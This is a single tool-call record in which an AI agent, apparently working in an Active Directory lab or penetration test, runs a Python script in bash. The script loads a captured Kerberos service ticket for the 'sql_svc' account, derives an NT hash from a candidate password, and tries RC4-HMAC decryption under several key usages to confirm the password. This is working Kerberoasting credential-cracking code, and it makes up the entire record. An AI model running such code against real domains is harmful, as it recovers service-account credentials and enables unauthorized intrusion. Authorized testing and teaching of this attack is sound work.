# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","command":"python3 - \u003c\u003c'PY'\nimport hmac, hashlib, struct\nfrom Crypto.Hash import MD4\nfrom Crypto.Cipher import ARC4\ndef nt(pw):\n    h=MD4.new(); h.update(pw.encode('utf-16le')); return h.digest()\ndef rc4hmac_decrypt(k, usage, cipher):\n    ke = hmac.new(k, struct.pack('\u003cI', usage), hashlib.md5).digest()\n    return ARC4.new(ke).decrypt(cipher)\nline=[l for l in open('/tmp/north_tgs.txt') if 'sql_svc' in l][0].strip()\np=line.split('$'); cs=bytes.fromhex(p[6]); ct=bytes.fromhex(p[7])\nk=nt('YouWillNotKerboroast1ngMeeeeee')\nprint('NT hash', k.hex())\nfor usage in (2,8,3,9):\n    for name,data in [('cipher-only',ct),('full',cs+ct)]:\n        pt=rc4hmac_decrypt(k,usage,data)\n        print(f'usage={usage} {name} head={pt[:6].hex()}', 'MATCH' if pt[:1] in (b'\\x63',b'\\x79') else '')\nPY","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport hmac, hashlib, struct\nfrom Crypto.Hash import MD4\nfrom Crypto.Cipher import ARC4\ndef nt(pw):\n    h=MD4.new(); h.update(pw.encode('utf-16le')); return h.digest()\ndef rc4hmac_decrypt(k, usage, cipher):\n    ke = hmac.new(k, struct.pack('\u003cI', usage), hashlib.md5).digest()\n    return ARC4.new(ke).decrypt(cipher)\nline=[l for l in open('/tmp/north_tgs.txt') if 'sql_svc' in l][0].strip()\np=line.split('$'); cs=bytes.fromhex(p[6]); ct=bytes.fromhex(p[7])\nk=nt('YouWillNotKerboroast1ngMeeeeee')\nprint('NT hash', k.hex())\nfor usage in (2,8,3,9):\n    for name,data in [('cipher-only',ct),('full',cs+ct)]:\n        pt=rc4hmac_decrypt(k,usage,data)\n        print(f'usage={usage} {name} head={pt[:6].hex()}', 'MATCH' if pt[:1] in (b'\\x63',b'\\x79') else '')\nPY","timeout":120},"identifier":"tgs_key_derivation_test"}
```

